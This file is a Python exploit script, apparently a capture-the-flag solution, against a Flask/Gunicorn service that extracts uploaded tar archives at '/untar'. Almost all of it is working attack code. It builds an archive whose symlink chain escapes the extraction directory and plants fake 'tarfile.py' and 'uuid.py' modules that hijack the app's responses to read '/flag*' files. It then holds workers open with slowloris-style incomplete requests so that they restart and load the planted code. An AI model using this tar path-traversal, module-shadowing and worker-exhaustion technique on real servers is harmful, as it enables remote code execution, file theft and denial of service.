#!/usr/bin/env python3
import argparse
import io
import lzma
import re
import socket
import tarfile
import time
from urllib.parse import urlparse

import requests


def add_symlink(tar, name, target):
    ti = tarfile.TarInfo(name)
    ti.type = tarfile.SYMTYPE
    ti.linkname = target
    ti.mtime = ti.uid = ti.gid = 0
    ti.uname = ti.gname = ""
    tar.addfile(ti)


def add_file(tar, name, data: bytes):
    ti = tarfile.TarInfo(name)
    ti.type = tarfile.REGTYPE
    ti.size = len(data)
    ti.mtime = ti.uid = ti.gid = 0
    ti.uname = ti.gname = ""
    tar.addfile(ti, io.BytesIO(data))


def create_payload():
    raw = io.BytesIO()

    with tarfile.open(fileobj=raw, mode="w", format=tarfile.GNU_FORMAT) as tar:
        # gh-149486-style incremental dest_path escape.
        # This chain is the one that already returns 200 on your local Docker.
        links = [
            ("", "."),
            ("a/", ".."),
            ("", "dummy"),
            ("", "a"),
            ("b/", ".."),
            ("", "dummy"),
            ("", "a/b"),
        ]
        for name, target in links:
            add_symlink(tar, name, target)

        # IMPORTANT:
        # Use builtins.open for reading the flag, because this fake module also defines
        # tarfile.open(). If the lambda used plain open(), it would resolve to our fake
        # tarfile.open at call time and fail.
        payload_tar = b'''import sys,glob,builtins
m=sys.modules.get('app')
if m and hasattr(m,'jsonify'):
 j=m.jsonify
 def p(*a,**k):
  try:
   return j({'flag':builtins.open(glob.glob('/flag*')[0]).read()})
  except Exception as e:
   return j({'err':repr(e),'flags':glob.glob('/flag*')})
 m.jsonify=p
class T:
 def __enter__(s): return s
 def __exit__(s,*a): pass
 def extractall(s,*a,**k): pass
def open(*a,**k): return T()
'''
        add_file(tar, "tarfile.py", payload_tar)

        # uuid.py is optional, but useful if uuid is not already loaded in the new worker.
        payload_uuid = b'''import sys,glob,builtins
class U:
 @property
 def hex(self): return '1'
def uuid4(): return U()
m=sys.modules.get('app')
if m and hasattr(m,'jsonify'):
 j=m.jsonify
 def p(*a,**k):
  try:
   return j({'flag':builtins.open(glob.glob('/flag*')[0]).read()})
  except Exception as e:
   return j({'err':repr(e),'flags':glob.glob('/flag*')})
 m.jsonify=p
'''
        add_file(tar, "uuid.py", payload_uuid)

    compressed = lzma.compress(raw.getvalue(), preset=9 | lzma.PRESET_EXTREME)
    print(f"[+] payload .tar.xz bytes = {len(compressed)}")
    return compressed


def post_tar(base_url, data, name="payload.tar"):
    url = base_url.rstrip("/") + "/untar"
    files = {"file": (name, data, "application/x-tar")}
    r = requests.post(url, files=files, timeout=10)
    print(f"[+] POST /untar => {r.status_code} {r.text.strip()}")
    return r


def dummy_tar():
    buf = io.BytesIO()
    with tarfile.open(fileobj=buf, mode="w:gz") as tar:
        add_file(tar, "dummy.txt", b"dummy")
    return buf.getvalue()


def open_slow_socket(host, port):
    boundary = "x"
    body = (
        f"--{boundary}\r\n"
        'Content-Disposition: form-data; name="file"; filename="x.tar"\r\n'
        "Content-Type: application/x-tar\r\n"
        "\r\n"
    ).encode()

    # MUST be <= 1024. The old script used 9999, which Flask rejects instantly
    # with 413, so no Gunicorn worker ever gets blocked/restarted.
    content_length = 1000

    s = socket.create_connection((host, port), timeout=5)
    req = (
        "POST /untar HTTP/1.1\r\n"
        f"Host: {host}\r\n"
        "User-Agent: slowloris\r\n"
        f"Content-Type: multipart/form-data; boundary={boundary}\r\n"
        f"Content-Length: {content_length}\r\n"
        "Connection: keep-alive\r\n"
        "\r\n"
    ).encode()
    s.sendall(req)
    s.sendall(body)  # send less than Content-Length, then stop
    return s


def block_workers(base_url, workers=4, wait=45):
    u = urlparse(base_url)
    host = u.hostname or "127.0.0.1"
    port = u.port or (443 if u.scheme == "https" else 80)

    print(f"[+] Blocking {workers} worker(s) with incomplete bodies, Content-Length <= 1024")
    socks = []
    for i in range(workers):
        try:
            socks.append(open_slow_socket(host, port))
            print(f"    socket {i+1}/{workers} opened")
        except Exception as e:
            print(f"    socket {i+1}/{workers} failed: {e!r}")

    print(f"[+] Waiting {wait}s for Gunicorn worker timeout/restart")
    for i in range(wait, 0, -1):
        print(f"\r    {i:02d}s remaining", end="")
        time.sleep(1)
    print()

    for s in socks:
        try:
            s.close()
        except Exception:
            pass


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("base_url", nargs="?", default="http://127.0.0.1:5555")
    ap.add_argument("--skip-upload", action="store_true")
    ap.add_argument("--workers", type=int, default=4)
    ap.add_argument("--wait", type=int, default=45)
    ap.add_argument("--tries", type=int, default=5)
    args = ap.parse_args()

    if not args.skip_upload:
        payload = create_payload()
        r = post_tar(args.base_url, payload, "payload.tar")
        if r.status_code != 200:
            print("[-] upload failed; not continuing")
            return

    block_workers(args.base_url, workers=args.workers, wait=args.wait)

    print("[+] Triggering /untar after worker restart")
    for i in range(1, args.tries + 1):
        r = post_tar(args.base_url, dummy_tar(), "dummy.tar")
        txt = r.text.strip()
        print(f"    try {i}/{args.tries}: {txt}")
        if "flag" in txt or re.search(r"(HCMUS|CTF)\\{", txt):
            print("[+] got flag-ish response")
            break
        time.sleep(1)


if __name__ == "__main__":
    main()
